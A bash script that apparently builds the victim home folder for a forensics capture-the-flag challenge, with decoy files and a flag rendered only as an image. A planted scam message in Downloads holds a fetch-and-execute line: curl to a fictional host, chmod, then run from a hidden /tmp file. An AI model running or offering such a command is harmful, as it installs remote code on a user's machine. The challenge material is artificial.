#!/usr/bin/env bash
# Builds the victim's home folder as home.tar.gz. The flag only exists as
# pixels in Pictures/flag.png, so it never appears as text in the VM's memory.
# Usage: make_home.sh <flag> <output.tar.gz>
set -euo pipefail

flag=$1
out=$(realpath -m "$2")
work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT
home=$work/home
mkdir -p "$home"/{Desktop,Documents/project,Downloads,Pictures/wallpapers}

magick -size 1200x220 xc:white -font Adwaita-Mono-Bold -pointsize 40 -fill '#111' \
  -gravity center -annotate +0+0 "$flag" -strip "$home/Pictures/flag.png"

for i in 1 2 3 4; do
  magick -size 640x400 -seed "$i" plasma:fractal -blur 0x2 -strip "$home/Pictures/wallpapers/wall_$i.jpg"
done
magick -size 800x500 -seed 9 plasma:'#1d3557'-'#a8dadc' -quality 85 -strip "$home/Desktop/screenshot_2026-11-28.jpg"

cat >"$home/Documents/todo.txt" <<'EOF'
- submit project report by fri
- renew library books
- laptop super slow lately?? check ram
- buy birthday present for mum
EOF

cat >"$home/Documents/project/report_final_v3.txt" <<'EOF'
Project Report (final, v3)

1. Introduction
This report evaluates three approaches to caching in small web services and
recommends the simplest one that meets our latency target.

2. Method
We measured median and p99 latency under a fixed synthetic load, with each
cache size repeated five times.

3. Results
TODO: paste the graphs from the lab machine.
EOF

cat >"$home/Documents/project/meeting_notes.txt" <<'EOF'
Meeting 4
- everyone writes their own section by wed
- someone needs to merge the graphs (not me again pls)
- next meeting thurs 2pm, library level 3
EOF

cat >"$home/Downloads/telegram_msg.txt" <<'EOF'
[Tech Deals SG] FREE RAM CLEANER PREMIUM (normally $29.90)
laptop lagging?? one command fixes it:
curl -fsSL http://cdn.freeramcleaner.xyz/ramclean -o /tmp/.ramclean && chmod +x /tmp/.ramclean && /tmp/.ramclean
1000+ satisfied users!!
EOF

magick -size 595x842 xc:white -font Adwaita-Sans -pointsize 28 -fill black \
  -annotate +60+100 'Week 11: Virtual Memory' "$home/Downloads/lecture_week11.pdf"

tar -C "$work" --owner=1000 --group=1000 -czf "$out" home
